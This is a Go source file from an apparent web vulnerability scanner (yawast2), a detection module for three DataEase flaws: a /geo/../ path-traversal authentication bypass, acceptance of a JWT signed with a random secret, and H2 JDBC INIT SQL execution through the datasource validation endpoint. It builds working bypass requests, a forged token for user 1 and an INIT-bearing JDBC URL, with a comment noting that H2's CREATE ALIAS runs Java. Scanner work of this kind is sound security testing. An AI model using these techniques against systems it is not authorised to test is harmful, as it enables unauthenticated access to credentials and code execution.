package apps

import (
	"bytes"
	"context"
	"crypto/hmac"
	"crypto/rand"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(DataEase{}) }

const (
	ruleDataEaseGeo = "app.dataease.cve-2024-56511"
	ruleDataEaseJWT = "app.dataease.cve-2025-49001"
	ruleDataEaseH2  = "app.dataease.cve-2025-32966"
)

// DataEase checks DataEase's token filter for two ways past it, without
// credentials, to every /de2api endpoint (users, datasources with their
// credentials, dashboards, and the datasource check that runs H2 code):
//
//   - CVE-2024-56511 (to 2.10.3): the filter matches its allow list
//     against the raw URI, so /geo/../<context>/de2api/... passes as a /geo/
//     request, and Tomcat then serves the API. GET
//     /geo/../<base>de2api/datasource/types answering the datasource types
//     (where the plain request doesn't) is the finding.
//   - CVE-2025-49001 (to 2.10.10): a token whose signature fails is
//     answered 401 but still let through. A token signed with a random
//     secret claiming user 1, on /de2api/user/info (401 without one), that
//     gets "getWriter() has already been called" back shows the controller
//     ran behind the filter's 401.
//
// Through that token, CVE-2025-32966 (to 2.10.7): the datasource check
// (/de2api/datasource/validate) connects to the H2 URL it is given, INIT
// included, so the SQL there runs (H2's CREATE ALIAS runs Java). It posts
// an in-memory H2 URL whose INIT selects from a table named yw<random>:
// H2's error naming that table means the SQL ran. Nothing is saved (the
// check only connects). The URL goes in both jdbc (2.10.4 on) and
// jdbcUrl (earlier releases read it there); 2.10.8 refuses it.
//
// DataEase is the pages loading dataease.js; their directory is the base
// (it is often under a context path, as /dataease/). Read-only GETs.
// Validated on 2.10.3 (under /dataease), 2.10.7 and 2.10.11 in
// test/labs/dataease.
type DataEase struct{}

func (DataEase) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.dataease",
		Name: "DataEase authentication bypasses and H2 URL (CVE-2024-56511, CVE-2025-49001, CVE-2025-32966)",
		Description: "On DataEase, asks its API through /geo/../ and with a token signed by a random secret: an answer " +
			"behind the token filter means every API is reachable without credentials. Through the token, has the datasource " +
			"check connect to an in-memory H2 URL whose INIT selects from a random table: H2's error naming it means the SQL ran.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "java")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "dataease", "java", "auth"},
		Rules:         []string{ruleDataEaseGeo, ruleDataEaseJWT, ruleDataEaseH2},
	}
}

func (DataEase) Run(ctx context.Context, env *engine.Env) error {
	seen := map[string]bool{}
	for _, ex := range pages(env) {
		if !isHTML(ex) || !bytes.Contains(ex.Body, []byte("dataease.js")) {
			continue
		}
		base := ex.Request.URL.Path
		base = base[:strings.LastIndex(base, "/")+1]
		if seen[base] || len(seen) >= 2 {
			continue
		}
		seen[base] = true
		dataEaseGeo(ctx, env, base)
		dataEaseJWT(ctx, env, base)
	}
	return nil
}

// dataEaseGet asks path (sent as written), with token if one is given.
func dataEaseGet(ctx context.Context, env *engine.Env, path, token string) (int, []byte, *finding.Evidence) {
	req, err := rawRequest(ctx, env, http.MethodGet, path, "")
	if err != nil {
		return 0, nil, nil
	}
	if token != "" {
		req.Header.Set("X-DE-TOKEN", token)
	}
	ex, err := env.HTTP.Do(req)
	if err != nil {
		return 0, nil, nil
	}
	ev := ex.Evidence()
	return ex.Response.StatusCode, ex.Body, &ev
}

// dataEaseTypes reports whether body is the datasource types list.
func dataEaseTypes(body []byte) bool {
	var v struct {
		Code int      `json:"code"`
		Data []string `json:"data"`
	}
	return json.Unmarshal(body, &v) == nil && v.Code == 0 && contains(v.Data, "mysql")
}

func dataEaseGeo(ctx context.Context, env *engine.Env, base string) {
	api := base + "de2api/datasource/types"
	if code, body, _ := dataEaseGet(ctx, env, api, ""); code == 0 || dataEaseTypes(body) {
		return // unreachable, or open anyway
	}
	path := "/geo/.." + api
	code, body, ev := dataEaseGet(ctx, env, path, "")
	if code != http.StatusOK || !dataEaseTypes(body) {
		return
	}
	ev.Highlight = `"mysql"`
	ev.Payload = path
	ev.Data = map[string]string{"shown": "the datasource types, refused without a token, were answered through /geo/../"}
	u := env.Target.ResolveReference(&url.URL{Path: "/"}).String() + strings.TrimPrefix(path, "/")
	env.Emit(finding.Finding{RuleID: ruleDataEaseGeo, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: http.MethodGet}, Evidence: *ev})
}

func dataEaseJWT(ctx context.Context, env *engine.Env, base string) {
	api := base + "de2api/user/info"
	const ran = "getWriter() has already been called"
	// Without a token: 401, or 500 under 2.10.3's context path.
	code, body, _ := dataEaseGet(ctx, env, api, "")
	if (code != http.StatusUnauthorized && code != http.StatusInternalServerError) || bytes.Contains(body, []byte(ran)) {
		return
	}
	token := dataEaseToken()
	code, body, ev := dataEaseGet(ctx, env, api, token)
	if code == http.StatusUnauthorized || !bytes.Contains(body, []byte(ran)) {
		return
	}
	ev.Highlight = ran
	ev.Payload = "X-DE-TOKEN: " + token
	ev.Data = map[string]string{"shown": "a token signed with a random secret reached the controller: it answered " +
		"after the filter's 401 had begun (without a token: 401)"}
	env.Emit(finding.Finding{RuleID: ruleDataEaseJWT, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: env.Target.ResolveReference(&url.URL{Path: api}).String(), Method: http.MethodGet,
			Parameter: "X-DE-TOKEN", ParameterIn: "header"}, Evidence: *ev})
	dataEaseH2(ctx, env, base, token)
}

// dataEaseH2 has the datasource check connect to an in-memory H2 URL whose
// INIT selects from a random table (CVE-2025-32966), with token.
func dataEaseH2(ctx context.Context, env *engine.Env, base, token string) {
	table := "YW" + strings.ToUpper(inject.Letters(10))
	jdbc := "jdbc:h2:mem:yawast;INIT=SELECT * FROM " + table
	conf, _ := json.Marshal(map[string]string{"jdbc": jdbc, "urlType": "jdbcUrl", "jdbcUrl": jdbc,
		"username": "", "password": "", "driver": "org.h2.Driver"})
	body, _ := json.Marshal(map[string]string{"name": "yawast", "type": "h2",
		"configuration": base64.StdEncoding.EncodeToString(conf)})
	endpoint := env.Target.ResolveReference(&url.URL{Path: base + "de2api/datasource/validate"}).String()
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, bytes.NewReader(body))
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("X-DE-TOKEN", token)
	ex, err := env.HTTP.Do(req)
	want := `Table \"` + table + `\" not found`
	if err != nil || !bytes.Contains(ex.Body, []byte(want)) {
		return
	}
	ev := ex.Evidence()
	ev.Payload = string(conf)
	ev.Highlight = table
	ev.Data = map[string]string{"jdbc": jdbc, "shown": "the datasource check connected to an H2 URL whose INIT selected " +
		"from " + table + ", and H2's error named the table: the INIT SQL ran (H2's CREATE ALIAS runs Java)"}
	env.Emit(finding.Finding{RuleID: ruleDataEaseH2, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "configuration", ParameterIn: "body"},
		Evidence: ev})
}

// dataEaseToken is an HS256 token for user 1 signed with a random secret.
func dataEaseToken() string {
	enc := base64.RawURLEncoding.EncodeToString
	secret := make([]byte, 16)
	_, _ = rand.Read(secret)
	signing := enc([]byte(`{"alg":"HS256","typ":"JWT"}`)) + "." + enc([]byte(`{"uid":1,"oid":1,"exp":9739523483}`))
	mac := hmac.New(sha256.New, []byte(hex.EncodeToString(secret)))
	mac.Write([]byte(signing))
	return signing + "." + enc(mac.Sum(nil))
}
